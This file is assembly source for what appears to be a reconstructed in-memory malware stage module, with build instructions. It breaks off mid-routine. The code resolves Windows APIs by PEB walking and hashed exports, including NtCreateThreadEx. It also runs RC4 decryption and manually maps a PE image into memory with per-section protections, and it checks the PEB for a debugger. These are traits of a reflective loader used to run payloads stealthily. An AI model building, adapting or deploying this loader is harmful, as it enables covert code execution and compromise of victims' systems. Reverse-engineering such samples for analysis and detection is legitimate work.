/*
 * stage_core_rtl_x86 - reconstructed position-independent x86-32 stage module
 * original record: 33_stage_core_rtl_x86.bin (11024 bytes)
 *
 * Build: clang --target=i386-unknown-linux-gnu -c this.S -o obj; llvm-objcopy -O binary --only-section=.text obj out.bin
 * Layout: all code is position-independent and follows the original linear layout;
 *         the final 16 bytes are a constant tail table (all 0xff / 0x00) preserved as .byte.
 * Entry:  offset 0x0
 * API resolution: no IAT/imports.  A PEB module walk (module-name hash at 0x10b0)
 *         finds loaded DLLs; the export resolver at 0xfa0 resolves exports by the custom
 *         32-bit hash in the helper at 0x15b0 (see inline API-hash comments).
 * Wait logic: RTL variant; no WaitForSingleObject call, returns to the caller after setup.
 * Encrypted data: none embedded as a ciphertext blob; string/fragment constants are built from
 *         immediates and annotated below.  Server-side RC4 wrapping is outside this module.
 */
.intel_syntax noprefix
.text
.globl _start

/* entry stub: stack alignment / argument shuffle, then jump to the module initializer */
.L0:
_start:
    push ecx   /* entry point (PIC) */
.L1:
    push edx
.L2:
    push edi
.L3:
    push esi
.L4:
    call .L1610
.L9:
    pop edi
.La:
    pop edi
.Lb:
    pop ecx
.Lc:
    pop edx
.Ld:
    push eax
.Le:
    push edi
.Lf:
    push ecx
.L10:
    push edx
.L11:
    call .L1610
.L16:
    pop ecx
.L17:
    pop ecx
.L18:
    pop edx
.L19:
    pop esi
.L1a:
    push edx
.L1b:
    push esi
.L1c:
    push ecx
.L1d:
    push eax
.L1e:
    call .L1700
.L23:
    mov eax, dword ptr [esp + 0x1c]
.L27:
    call .L85
.L2c:
    ret
.L2d:
    mov eax, dword ptr [esp + 0x10]
.L31:
    call .L79
.L36:
    ret
.L37:
    mov eax, dword ptr [esp + 0x18]
.L3b:
    call .L7f
.L40:
    ret
.L41:
    mov eax, dword ptr [esp + 0x30]
.L45:
    call .L8b
.L4a:
    ret
.L4b:
    mov eax, dword ptr [esp + 0x18]
.L4f:
    call .L7f
.L54:
    ret
.L55:
    mov eax, dword ptr [esp + 0xc]
.L59:
    call .L73
.L5e:
    ret
.L5f:
    mov eax, dword ptr [esp + 0xc]
.L63:
    call .L73
.L68:
    ret
.L69:
    mov eax, dword ptr [esp + 0xc]
.L6d:
    call .L73
.L72:
    ret
.L73:
    mov edx, esp
.L75:
    jmp dword ptr [esp + 0x14]
.L79:
    mov edx, esp
.L7b:
    jmp dword ptr [esp + 0x18]
.L7f:
    mov edx, esp
.L81:
    jmp dword ptr [esp + 0x20]
.L85:
    mov edx, esp
.L87:
    jmp dword ptr [esp + 0x24]
.L8b:
    mov edx, esp
.L8d:
    jmp dword ptr [esp + 0x38]
.L91:
    mov eax, dword ptr [esp]
.L94:
    ret
.L95:
    mov ebx, dword ptr [esp + 8]
.L99:
    mov eax, dword ptr [ebx + 8]
.L9c:
    mov dword ptr [esp + 0xc], eax
.La0:
    xor eax, eax
.La2:
    mov dword ptr [esp + 8], eax
.La6:
    mov eax, dword ptr [ebx + 4]
.La9:
    mov dword ptr [esp + 4], eax
.Lad:
    mov eax, dword ptr [ebx]
.Laf:
    jmp eax
.Lb1:
    .byte 0x66,0x90   /* nop */
.Lb3:
    nop
.Lb4:
    .byte 0x66,0x90   /* nop */
.Lb6:
    .byte 0x66,0x90   /* nop */
.Lb8:
    .byte 0x66,0x90   /* nop */
.Lba:
    .byte 0x66,0x90   /* nop */
.Lbc:
    .byte 0x66,0x90   /* nop */
.Lbe:
    .byte 0x66,0x90   /* nop */
.Lc0:
    push ebp
.Lc1:
    xor eax, eax
.Lc3:
    push edi
.Lc4:
    push esi
.Lc5:
    push ebx
.Lc6:
    sub esp, 0x110
.Lcc:
    mov ebp, dword ptr [esp + 0x130]
.Ld3:
    lea esi, [esp + 0x10]
.Ld7:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.Lde:
    .byte 0x66,0x90   /* nop */
.Le0:
    mov byte ptr [esi + eax], al
.Le3:
    add eax, 1
.Le6:
    cmp eax, 0x100
.Leb:
    jne short .Le0
.Led:
    xor ebx, ebx
.Lef:
    xor ecx, ecx
.Lf1:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.Lf8:
    mov eax, ecx
.Lfa:
    movzx edi, byte ptr [esi + ecx]
.Lfe:
    cdq
.Lff:
    idiv dword ptr [esp + 0x134]
.L106:
    mov eax, edi
.L108:
    add al, byte ptr [ebp + edx]
.L10c:
    add ebx, eax
.L10e:
    movzx ebx, bl
.L111:
    lea eax, [esi + ebx]
.L114:
    movzx edx, byte ptr [eax]
.L117:
    mov byte ptr [esi + ecx], dl
.L11a:
    mov edx, edi
.L11c:
    add ecx, 1
.L11f:
    mov byte ptr [eax], dl
.L121:
    cmp ecx, 0x100
.L127:
    jne short .Lf8
.L129:
    mov eax, dword ptr [esp + 0x12c]
.L130:
    mov dword ptr [esp], esi
.L133:
    mov dword ptr [esp + 0xc], eax
.L137:
    mov eax, dword ptr [esp + 0x124]
.L13e:
    mov dword ptr [esp + 8], eax
.L142:
    mov eax, dword ptr [esp + 0x128]
.L149:
    mov dword ptr [esp + 4], eax
.L14d:
    call .L160
.L152:
    add esp, 0x110
.L158:
    pop ebx
.L159:
    pop esi
.L15a:
    pop edi
.L15b:
    pop ebp
.L15c:
    ret
.L15d:
    nop
.L15e:
    nop
.L15f:
    nop
.L160:
    push ebp
.L161:
    push edi
.L162:
    push esi
.L163:
    push ebx
.L164:
    sub esp, 4
.L167:
    mov eax, dword ptr [esp + 0x24]
.L16b:
    mov edi, dword ptr [esp + 0x18]
.L16f:
    test eax, eax
.L171:
    je short .L1c4
.L173:
    xor ecx, ecx
.L175:
    xor ebx, ebx
.L177:
    xor edx, edx
.L179:
    mov dword ptr [esp], ecx
.L17c:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L180:
    add ebx, 1
.L183:
    movzx ecx, byte ptr [esp]
.L187:
    movzx ebx, bl
.L18a:
    lea esi, [edi + ebx]
.L18d:
    movzx eax, byte ptr [esi]
.L190:
    add ecx, eax
.L192:
    movzx ecx, cl
.L195:
    lea ebp, [edi + ecx]
.L198:
    mov dword ptr [esp], ecx
.L19b:
    movzx ecx, byte ptr [ebp]
.L19f:
    mov byte ptr [esi], cl
.L1a1:
    mov ecx, dword ptr [esp + 0x1c]
.L1a5:
    mov byte ptr [ebp], al
.L1a8:
    add al, byte ptr [esi]
.L1aa:
    mov esi, dword ptr [esp + 0x20]
.L1ae:
    movzx eax, al
.L1b1:
    movzx eax, byte ptr [edi + eax]
.L1b5:
    xor al, byte ptr [esi + edx]
.L1b8:
    mov byte ptr [ecx + edx], al
.L1bb:
    add edx, 1
.L1be:
    cmp edx, dword ptr [esp + 0x24]
.L1c2:
    jne short .L180
.L1c4:
    add esp, 4
.L1c7:
    pop ebx
.L1c8:
    pop esi
.L1c9:
    pop edi
.L1ca:
    pop ebp
.L1cb:
    ret
.L1cc:
    nop
.L1cd:
    nop
.L1ce:
    nop
.L1cf:
    nop
.L1d0:
    push ebp
.L1d1:
    xor ecx, ecx
.L1d3:
    push edi
.L1d4:
    push esi
.L1d5:
    push ebx
.L1d6:
    mov esi, dword ptr [esp + 0x14]
.L1da:
    xor ebx, ebx
.L1dc:
    mov ebp, dword ptr [esp + 0x18]
.L1e0:
    mov eax, ecx
.L1e2:
    movzx edi, byte ptr [esi + ecx]
.L1e6:
    cdq
.L1e7:
    idiv dword ptr [esp + 0x1c]
.L1eb:
    mov eax, edi
.L1ed:
    add al, byte ptr [ebp + edx]
.L1f1:
    add ebx, eax
.L1f3:
    movzx ebx, bl
.L1f6:
    lea eax, [esi + ebx]
.L1f9:
    movzx edx, byte ptr [eax]
.L1fc:
    mov byte ptr [esi + ecx], dl
.L1ff:
    mov edx, edi
.L201:
    add ecx, 1
.L204:
    mov byte ptr [eax], dl
.L206:
    cmp ecx, 0x100
.L20c:
    jne short .L1e0
.L20e:
    pop ebx
.L20f:
    pop esi
.L210:
    pop edi
.L211:
    pop ebp
.L212:
    ret
.L213:
    nop
.L214:
    nop
.L215:
    nop
.L216:
    nop
.L217:
    nop
.L218:
    nop
.L219:
    nop
.L21a:
    nop
.L21b:
    nop
.L21c:
    nop
.L21d:
    nop
.L21e:
    nop
.L21f:
    nop
.L220:
    push ebx
.L221:
    mov ebx, dword ptr [esp + 0xc]
.L225:
    xor eax, eax
.L227:
    mov ecx, dword ptr [esp + 8]
.L22b:
    test ebx, ebx
.L22d:
    jne short .L238
.L22f:
    mov ebx, ecx
.L231:
    mov eax, 0x20
.L236:
    xor ecx, ecx
.L238:
    test ebx, 0xffff0000
.L23e:
    jne short .L24a
.L240:
    shld ebx, ecx, 0x10
.L244:
    add eax, 0x10
.L247:
    shl ecx, 0x10
.L24a:
    test ebx, 0xff000000
.L250:
    jne short .L25c
.L252:
    shld ebx, ecx, 8
.L256:
    add eax, 8
.L259:
    shl ecx, 8
.L25c:
    test ebx, 0xf0000000
.L262:
    jne short .L26e
.L264:
    shld ebx, ecx, 4
.L268:
    add eax, 4
.L26b:
    shl ecx, 4
.L26e:
    test ebx, 0xc0000000
.L274:
    jne short .L27d
.L276:
    add eax, 2
.L279:
    shld ebx, ecx, 2
.L27d:
    mov edx, ebx
.L27f:
    pop ebx
.L280:
    not edx
.L282:
    shr edx, 0x1f
.L285:
    add eax, edx
.L287:
    ret
.L288:
    nop
.L289:
    nop
.L28a:
    nop
.L28b:
    nop
.L28c:
    nop
.L28d:
    nop
.L28e:
    nop
.L28f:
    nop
.L290:
    push ebp
.L291:
    push edi
.L292:
    xor edi, edi
.L294:
    push esi
.L295:
    push ebx
.L296:
    sub esp, 0x2c
.L299:
    mov ebp, dword ptr [esp + 0x44]
.L29d:
    mov eax, dword ptr [esp + 0x4c]
.L2a1:
    mov dword ptr [esp + 0x1c], 0
.L2a9:
    mov dword ptr [esp + 0x10], 0
.L2b1:
    mov edx, ebp
.L2b3:
    mov ebx, eax
.L2b5:
    shr eax, 0x1f
.L2b8:
    shr edx, 0x1f
.L2bb:
    mov esi, eax
.L2bd:
    neg eax
.L2bf:
    mov dword ptr [esp + 0x18], edx
.L2c3:
    mov edx, edi
.L2c5:
    adc edx, 0
.L2c8:
    mov dword ptr [esp + 0x20], eax
.L2cc:
    mov ecx, dword ptr [esp + 0x20]
.L2d0:
    neg edx
.L2d2:
    xor ecx, dword ptr [esp + 0x48]
.L2d6:
    mov dword ptr [esp + 0x24], edx
.L2da:
    mov eax, ecx
.L2dc:
    mov ecx, dword ptr [esp + 0x24]
.L2e0:
    xor ecx, ebx
.L2e2:
    add eax, esi
.L2e4:
    mov esi, dword ptr [esp + 0x18]
.L2e8:
    mov edx, ecx
.L2ea:
    mov ecx, dword ptr [esp + 0x40]
.L2ee:
    mov dword ptr [esp + 8], eax
.L2f2:
    adc edx, edi
.L2f4:
    mov edi, dword ptr [esp + 0x1c]
.L2f8:
    neg esi
.L2fa:
    mov dword ptr [esp + 0xc], edx
.L2fe:
    adc edi, 0
.L301:
    xor ecx, esi
.L303:
    neg edi
.L305:
    mov eax, ecx
.L307:
    xor edi, ebp
.L309:
    add eax, dword ptr [esp + 0x18]
.L30d:
    mov edx, edi
.L30f:
    adc edx, dword ptr [esp + 0x1c]
.L313:
    mov dword ptr [esp], eax
.L316:
    xor ebx, ebp
.L318:
    mov dword ptr [esp + 4], edx
.L31c:
    shr ebx, 0x1f
.L31f:
    mov edi, ebx
.L321:
    call .L350
.L326:
    mov dword ptr [esp + 0x18], edx
.L32a:
    xor edx, edx
.L32c:
    mov esi, eax
.L32e:
    neg edi
.L330:
    mov ebp, edx
.L332:
    mov eax, ebx
.L334:
    adc ebp, 0
.L337:
    xor esi, edi
.L339:
    mov ecx, esi
.L33b:
    mov esi, dword ptr [esp + 0x18]
.L33f:
    neg ebp
.L341:
    xor esi, ebp
.L343:
    add eax, ecx
.L345:
    adc edx, esi
.L347:
    add esp, 0x2c
.L34a:
    pop ebx
.L34b:
    pop esi
.L34c:
    pop edi
.L34d:
    pop ebp
.L34e:
    ret
.L34f:
    nop
.L350:
    push ebp
.L351:
    push edi
.L352:
    push esi
.L353:
    push ebx
.L354:
    sub esp, 0x44
.L357:
    mov eax, dword ptr [esp + 0x58]
.L35b:
    mov edx, dword ptr [esp + 0x5c]
.L35f:
    mov ecx, dword ptr [esp + 0x60]
.L363:
    mov ebx, dword ptr [esp + 0x64]
.L367:
    mov dword ptr [esp + 8], eax
.L36b:
    cmp eax, ecx
.L36d:
    mov eax, edx
.L36f:
    mov dword ptr [esp + 0xc], edx
.L373:
    sbb eax, ebx
.L375:
    mov dword ptr [esp + 0x18], ecx
.L379:
    mov dword ptr [esp + 0x1c], ebx
.L37d:
    jb .L518
.L383:
    mov ebp, dword ptr [esp + 0x1c]
.L387:
    mov edi, dword ptr [esp + 0x18]
.L38b:
    test ebp, ebp
.L38d:
    jne short .L3e0
.L38f:
    test edi, edi
.L391:
    je .L548
.L397:
    cmp dword ptr [esp + 0x18], 1
.L39c:
    je .L570
.L3a2:
    mov eax, dword ptr [esp + 0xc]
.L3a6:
    test eax, eax
.L3a8:
    jne short .L3e0
.L3aa:
    mov esi, dword ptr [esp + 0x68]
.L3ae:
    mov ecx, dword ptr [esp + 8]
.L3b2:
    mov ebx, dword ptr [esp + 0x18]
.L3b6:
    test esi, esi
.L3b8:
    je short .L3cd
.L3ba:
    mov eax, ecx
.L3bc:
    xor edx, edx
.L3be:
    div ebx
.L3c0:
    mov eax, dword ptr [esp + 0x68]
.L3c4:
    mov dword ptr [eax + 4], 0
.L3cb:
    mov dword ptr [eax], edx
.L3cd:
    mov eax, ecx
.L3cf:
    xor edx, edx
.L3d1:
    div ebx
.L3d3:
    xor ebx, ebx
.L3d5:
    mov ecx, eax
.L3d7:
    jmp .L507
.L3dc:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L3e0:
    mov edx, dword ptr [esp + 0x1c]
.L3e4:
    mov eax, dword ptr [esp + 0x18]
.L3e8:
    mov dword ptr [esp + 4], edx
.L3ec:
    mov dword ptr [esp], eax
.L3ef:
    call .L220
.L3f4:
    mov edi, dword ptr [esp + 8]
.L3f8:
    mov ebp, dword ptr [esp + 0xc]
.L3fc:
    mov ebx, eax
.L3fe:
    mov dword ptr [esp], edi
.L401:
    mov esi, ebp
.L403:
    mov dword ptr [esp + 4], ebp
.L407:
    call .L220
.L40c:
    mov edx, eax
.L40e:
    lea eax, [ebx + 1]
.L411:
    mov ebx, edi
.L413:
    sub eax, edx
.L415:
    xor edx, edx
.L417:
    mov ecx, eax
.L419:
    shrd ebx, ebp, cl
.L41c:
    shr esi, cl
.L41e:
    test al, 0x20
.L420:
    mov ecx, 0x40
.L425:
    cmovne ebx, esi
.L428:
    cmovne esi, edx
.L42b:
    sub ecx, eax
.L42d:
    xor edx, edx
.L42f:
    shld ebp, edi, cl
.L432:
    shl edi, cl
.L434:
    test cl, 0x20
.L437:
    cmovne ebp, edi
.L43a:
    cmovne edi, edx
.L43d:
    lea edx, [eax - 1]
.L440:
    mov dword ptr [esp + 8], edi
.L444:
    mov dword ptr [esp + 0xc], ebp
.L448:
    test al, al
.L44a:
    jle .L568
.L450:
    mov edi, dword ptr [esp + 0x18]
.L454:
    mov ebp, dword ptr [esp + 0x1c]
.L458:
    add edi, -1
.L45b:
    adc ebp, -1
.L45e:
    mov dword ptr [esp + 0x20], edi
.L462:
    xor eax, eax
.L464:
    mov dword ptr [esp + 0x24], ebp
.L468:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L46f:
    nop
.L470:
    shld esi, ebx, 1
.L474:
    add ebx, ebx
.L476:
    and eax, 1
.L479:
    mov ecx, ebx
.L47b:
    mov ebx, esi
.L47d:
    mov esi, dword ptr [esp + 0xc]
.L481:
    mov ebp, ebx
.L483:
    mov ebx, dword ptr [esp + 0xc]
.L487:
    shr esi, 0x1f
.L48a:
    or esi, ecx
.L48c:
    mov ecx, dword ptr [esp + 8]
.L490:
    mov edi, esi
.L492:
    shld ebx, ecx, 1
.L496:
    add ecx, ecx
.L498:
    or eax, ecx
.L49a:
    mov ecx, dword ptr [esp + 0x20]
.L49e:
    mov dword ptr [esp + 0xc], ebx
.L4a2:
    mov ebx, dword ptr [esp + 0x24]
.L4a6:
    mov dword ptr [esp + 8], eax
.L4aa:
    cmp ecx, esi
.L4ac:
    mov esi, dword ptr [esp + 0x1c]
.L4b0:
    sbb ebx, ebp
.L4b2:
    mov eax, ebx
.L4b4:
    mov ebx, dword ptr [esp + 0x18]
.L4b8:
    sar eax, 0x1f
.L4bb:
    mov ecx, ebx
.L4bd:
    and esi, eax
.L4bf:
    mov ebx, edi
.L4c1:
    and ecx, eax
.L4c3:
    mov dword ptr [esp + 0x14], esi
.L4c7:
    mov esi, ebp
.L4c9:
    mov dword ptr [esp + 0x10], ecx
.L4cd:
    sub ebx, dword ptr [esp + 0x10]
.L4d1:
    sbb esi, dword ptr [esp + 0x14]
.L4d5:
    sub edx, 1
.L4d8:
    cmp dl, 0xff
.L4db:
    jne short .L470
.L4dd:
    and eax, 1
.L4e0:
    mov edx, eax
.L4e2:
    mov ecx, dword ptr [esp + 0x68]
.L4e6:
    test ecx, ecx
.L4e8:
    je short .L4f3
.L4ea:
    mov eax, dword ptr [esp + 0x68]
.L4ee:
    mov dword ptr [eax], ebx
.L4f0:
    mov dword ptr [eax + 4], esi
.L4f3:
    mov esi, dword ptr [esp + 8]
.L4f7:
    mov edi, dword ptr [esp + 0xc]
.L4fb:
    shld edi, esi, 1
.L4ff:
    add esi, esi
.L501:
    or edx, esi
.L503:
    mov ebx, edi
.L505:
    mov ecx, edx
.L507:
    add esp, 0x44
.L50a:
    mov edx, ebx
.L50c:
    mov eax, ecx
.L50e:
    pop ebx
.L50f:
    pop esi
.L510:
    pop edi
.L511:
    pop ebp
.L512:
    ret
.L513:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L517:
    nop
.L518:
    mov ebp, dword ptr [esp + 0x68]
.L51c:
    xor ecx, ecx
.L51e:
    xor ebx, ebx
.L520:
    test ebp, ebp
.L522:
    je short .L507
.L524:
    mov edi, dword ptr [esp + 0x68]
.L528:
    mov eax, dword ptr [esp + 8]
.L52c:
    mov edx, dword ptr [esp + 0xc]
.L530:
    mov dword ptr [edi], eax
.L532:
    mov eax, ecx
.L534:
    mov dword ptr [edi + 4], edx
.L537:
    add esp, 0x44
.L53a:
    mov edx, ebx
.L53c:
    pop ebx
.L53d:
    pop esi
.L53e:
    pop edi
.L53f:
    pop ebp
.L540:
    ret
.L541:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L548:
    mov byte ptr [esp + 0x3f], 0
.L54d:
    mov eax, 1
.L552:
    movsx ecx, byte ptr [esp + 0x3f]
.L557:
    cdq
.L558:
    idiv ecx
.L55a:
    mov byte ptr [esp + 0x3f], al
.L55e:
    jmp .L3a2
.L563:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L567:
    nop
.L568:
    xor edx, edx
.L56a:
    jmp .L4e2
.L56f:
    nop
.L570:
    mov edi, dword ptr [esp + 0x68]
.L574:
    mov ecx, dword ptr [esp + 8]
.L578:
    mov ebx, dword ptr [esp + 0xc]
.L57c:
    test edi, edi
.L57e:
    je short .L507
.L580:
    mov eax, dword ptr [esp + 0x68]
.L584:
    mov dword ptr [eax], 0
.L58a:
    mov dword ptr [eax + 4], 0
.L591:
    jmp .L507
.L596:
    nop
.L597:
    nop
.L598:
    nop
.L599:
    nop
.L59a:
    nop
.L59b:
    nop
.L59c:
    nop
.L59d:
    nop
.L59e:
    nop
.L59f:
    nop
.L5a0:
    push ebp
.L5a1:
    push edi
.L5a2:
    push esi
.L5a3:
    push ebx
.L5a4:
    sub esp, 0x6c
.L5a7:
    mov ebx, dword ptr [esp + 0x80]
.L5ae:
    mov dword ptr [esp + 0x44], 0
.L5b6:
    mov dword ptr [esp + 0x48], 0
.L5be:
    mov eax, dword ptr [ebx + 0x11c]
.L5c4:
    mov dword ptr [esp + 0x4c], 0
.L5cc:
    mov ebp, dword ptr [eax + 0x3c]
.L5cf:
    mov edi, eax
.L5d1:
    mov dword ptr [esp + 0x38], eax
.L5d5:
    add ebp, eax
.L5d7:
    mov eax, dword ptr [ebp + 0x50]
.L5da:
    mov dword ptr [esp + 4], 0x4c
.L5e2:
    mov dword ptr [esp], 0
.L5e9:
    mov dword ptr [esp + 0x34], ebp
.L5ed:
    mov dword ptr [esp + 0x50], eax
.L5f1:
    call .L1610
.L5f6:
    mov esi, eax
.L5f8:
    mov eax, dword ptr [ebx + 0x110]
.L5fe:
    mov dword ptr [esi + 0xc], eax
.L601:
    mov eax, dword ptr [ebx]
.L603:
    mov dword ptr [esi + 0x40], eax
.L606:
    mov eax, dword ptr [ebx + 4]
.L609:
    mov dword ptr [esi + 0x44], eax
.L60c:
    mov eax, dword ptr [ebx + 8]
.L60f:
    mov dword ptr [esi + 0x48], eax
.L612:
    lea eax, [esp + 0x50]
.L616:
    mov dword ptr [esp + 0xc], eax
.L61a:
    lea eax, [esp + 0x4c]
.L61e:
    mov dword ptr [esp + 8], eax
.L622:
    lea eax, [esp + 0x48]
.L626:
    mov dword ptr [esp + 4], eax
.L62a:
    lea eax, [esp + 0x44]
.L62e:
    mov dword ptr [esp], eax
.L631:
    mov dword ptr [esp + 0x14], esi
.L635:
    mov dword ptr [esp + 0x10], ebx
.L639:
    call .L21a0
.L63e:
    mov eax, dword ptr [ebp + 0x54]
.L641:
    mov dword ptr [esp + 4], edi
.L645:
    mov dword ptr [esp + 8], eax
.L649:
    mov eax, dword ptr [esp + 0x48]
.L64d:
    mov dword ptr [esp], eax
.L650:
    call .L2390
.L655:
    movzx eax, word ptr [ebp + 0x14]
.L659:
    lea edi, [ebp + eax + 0x18]
.L65d:
    movzx eax, word ptr [ebp + 6]
.L661:
    test eax, eax
.L663:
    je short .L6a9
.L665:
    lea ebp, [eax - 1]
.L668:
    mov dword ptr [esp + 0x80], ebx
.L66f:
    mov ebx, ebp
.L671:
    mov ebp, dword ptr [esp + 0x38]
.L675:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L678:
    mov eax, dword ptr [edi + 0x10]
.L67b:
    sub ebx, 1
.L67e:
    add edi, 0x28
.L681:
    mov dword ptr [esp + 8], eax
.L685:
    mov eax, dword ptr [edi - 0x14]
.L688:
    add eax, ebp
.L68a:
    mov dword ptr [esp + 4], eax
.L68e:
    mov eax, dword ptr [esp + 0x48]
.L692:
    add eax, dword ptr [edi - 0x1c]
.L695:
    mov dword ptr [esp], eax
.L698:
    call .L2390
.L69d:
    cmp ebx, -1
.L6a0:
    jne short .L678
.L6a2:
    mov ebx, dword ptr [esp + 0x80]
.L6a9:
    mov edi, dword ptr [esp + 0x34]
.L6ad:
    lea eax, [esp + 0x48]
.L6b1:
    mov dword ptr [esp + 4], eax
.L6b5:
    mov dword ptr [esp], edi
.L6b8:
    call .L1490
.L6bd:
    mov ecx, dword ptr [edi + 0x28]
.L6c0:
    mov eax, dword ptr [esp + 0x48]
.L6c4:
    add ecx, eax
.L6c6:
    add eax, dword ptr [eax + 0x3c]
.L6c9:
    movzx edx, word ptr [eax + 0x14]
.L6cd:
    mov dword ptr [esp + 0x38], ecx
.L6d1:
    movzx ecx, word ptr [eax + 6]
.L6d5:
    lea ebp, [eax + edx + 0x18]
.L6d9:
    mov eax, dword ptr [ebx + 0x114]
.L6df:
    mov dword ptr [esp + 0x34], ecx
.L6e3:
    mov dword ptr [esi], eax
.L6e5:
    mov eax, dword ptr [ebx + 0x118]
.L6eb:
    mov dword ptr [esi + 4], eax
.L6ee:
    mov dword ptr [esp + 4], 8
.L6f6:
    mov eax, dword ptr [ebx + 0x124]
.L6fc:
    mov dword ptr [esp], eax
.L6ff:
    call .L1610
.L704:
    mov edx, dword ptr [esp + 0x50]
.L708:
    mov ecx, dword ptr [esp + 0x34]
.L70c:
    mov dword ptr [esi + 0x18], ebp
.L70f:
    mov dword ptr [esi + 8], eax
.L712:
    mov eax, dword ptr [esp + 0x48]
.L716:
    mov dword ptr [esi + 0x14], edx
.L719:
    mov dword ptr [esi + 0x1c], ecx
.L71c:
    mov edx, dword ptr fs:[0x30]
.L723:
    mov edx, dword ptr [edx + 0x68]
.L726:
    mov dword ptr [esi + 0x10], eax
.L729:
    and edx, 0x70
.L72c:
    cmp dl, 0x70
.L72f:
    je .La87
.L735:
    lea edi, [ecx - 1]
.L738:
    test ecx, ecx
.L73a:
    jne short .L787
.L73c:
    jmp .L7d0
.L741:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L748:
    mov eax, dword ptr [esp + 0x5c]
.L74c:
    mov dword ptr [esp + 0x10], eax
.L750:
    lea eax, [esp + 0x58]
.L754:
    lea ecx, [esp + 0x5c]
.L758:
    sub edi, 1
.L75b:
    mov dword ptr [esp + 0xc], eax
.L75f:
    lea eax, [esp + 0x54]
.L763:
    add ebp, 0x28
.L766:
    mov dword ptr [esp + 0x14], ecx
.L76a:
    mov dword ptr [esp + 8], eax
.L76e:
    mov dword ptr [esp + 4], 0xffffffff
.L776:
    mov dword ptr [esp], ebx
.L779:
    call .L2950
.L77e:
    cmp edi, -1
.L781:
    je short .L7d0
.L783:
    mov eax, dword ptr [esp + 0x48]
.L787:
    add eax, dword ptr [ebp + 0xc]
.L78a:
    mov dword ptr [esp + 0x54], eax
.L78e:
    mov eax, dword ptr [ebp + 8]
.L791:
    mov dword ptr [esp + 0x5c], 0
.L799:
    mov dword ptr [esp + 0x58], eax
.L79d:
    mov eax, dword ptr [ebp + 0x24]
.L7a0:
    test eax, 0x40000000
.L7a5:
    je short .L7b2
.L7a7:
    cdq
.L7a8:
    and edx, 2
.L7ab:
    add edx, 2
.L7ae:
    mov dword ptr [esp + 0x5c], edx
.L7b2:
    and eax, 0x60000000
.L7b7:
    cmp eax, 0x60000000
.L7bc:
    jne short .L748
.L7be:
    mov dword ptr [esp + 0x5c], 0x20
.L7c6:
    mov eax, 0x20
.L7cb:
    jmp .L74c
.L7d0:
    mov edx, dword ptr [ebx + 0x11c]
.L7d6:
    mov eax, dword ptr fs:[0x18]
.L7dc:
    mov dword ptr [esp + 8], edx
.L7e0:
    mov dword ptr [esp + 4], 0
.L7e8:
    mov eax, dword ptr [eax + 0x30]
.L7eb:
    mov eax, dword ptr [eax + 0x18]
.L7ee:
    mov dword ptr [esp], eax
.L7f1:
    call dword ptr [ebx + 0x64]
.L7f4:
    sub esp, 0xc
.L7f7:
    call .L1210
.L7fc:
    test eax, eax
.L7fe:
    je .Laa8
.L804:
    mov dword ptr [esp + 8], 0
.L80c:
    mov dword ptr [esp + 4], 0
.L814:
    mov dword ptr [esp], 0xffffffff
.L81b:
    call dword ptr [ebx + 0xb0]
.L821:
    sub esp, 0xc
.L824:
    mov eax, dword ptr [esi + 0x28]
.L827:
    test eax, eax
.L829:
    je .L8d8
.L82f:
    mov edx, dword ptr [ebx + 0x5c]
.L832:
    test edx, edx
.L834:
    je .L8d8
.L83a:
    mov edx, dword ptr [eax + 0x3c]
.L83d:
    mov eax, dword ptr [eax + edx + 0x50]
.L841:
    mov edx, dword ptr [esi + 0x34]
.L844:
    mov dword ptr [esp], 0
.L84b:
    shr edx, 4
.L84e:
    add eax, 0xfff
.L853:
    lea edi, [edx*8]
.L85a:
    and eax, 0xfffff000
.L85f:
    mov dword ptr [esp + 0x3c], edx
.L863:
    mov dword ptr [esp + 4], edi
.L867:
    mov dword ptr [esp + 0x34], eax
.L86b:
    call .L1610
.L870:
    mov edx, dword ptr [esp + 0x3c]
.L874:
    mov ebp, eax
.L876:
    test edx, edx
.L878:
    je short .L893
.L87a:
    mov ecx, dword ptr [esi + 0x38]
.L87d:
    add edi, eax
.L87f:
    nop
.L880:
    mov dword ptr [eax], ecx
.L882:
    add eax, 8
.L885:
    add ecx, 0x10
.L888:
    mov dword ptr [eax - 4], 1
.L88f:
    cmp edi, eax
.L891:
    jne short .L880
.L893:
    mov eax, dword ptr [esp + 0x34]
.L897:
    mov dword ptr [esp + 0xc], edx
.L89b:
    mov dword ptr [esp + 0x10], ebp
.L89f:
    mov dword ptr [esp + 8], eax
.L8a3:
    mov eax, dword ptr [esi + 0x28]
.L8a6:
    mov dword ptr [esp], 0xffffffff
.L8ad:
    mov dword ptr [esp + 4], eax
.L8b1:
    call dword ptr [ebx + 0x5c]
.L8b4:
    sub esp, 0x14
.L8b7:
    mov eax, dword ptr fs:[0x18]
.L8bd:
    mov dword ptr [esp + 8], ebp
.L8c1:
    mov dword ptr [esp + 4], 0
.L8c9:
    mov eax, dword ptr [eax + 0x30]
.L8cc:
    mov eax, dword ptr [eax + 0x18]
.L8cf:
    mov dword ptr [esp], eax
.L8d2:
    call dword ptr [ebx + 0x64]
.L8d5:
    sub esp, 0xc
.L8d8:
    mov eax, dword ptr [ebx]
.L8da:
    mov dword ptr [esp + 4], 0x7d7f8ad8   /* API hash 0x7d7f8ad8 -> RtlInitializeResource */
.L8e2:
    mov dword ptr [esp], ebx
.L8e5:
    mov dword ptr [esp + 8], eax
.L8e9:
    call .Lfa0
.L8ee:
    mov dword ptr [esi + 0x3c], eax
.L8f1:
    mov eax, dword ptr [esp + 0x84]
.L8f8:
    cmp dword ptr [eax + 0x14], 2
.L8fc:
    je .La90
.L902:
    mov eax, dword ptr [ebx]
.L904:
    mov dword ptr [esp + 4], 0xd91c3f58   /* API hash 0xd91c3f58 -> NtCreateThreadEx */
.L90c:
    mov dword ptr [esp], ebx
.L90f:
    mov dword ptr [esp + 8], eax
.L913:
    call .Lfa0
.L918:
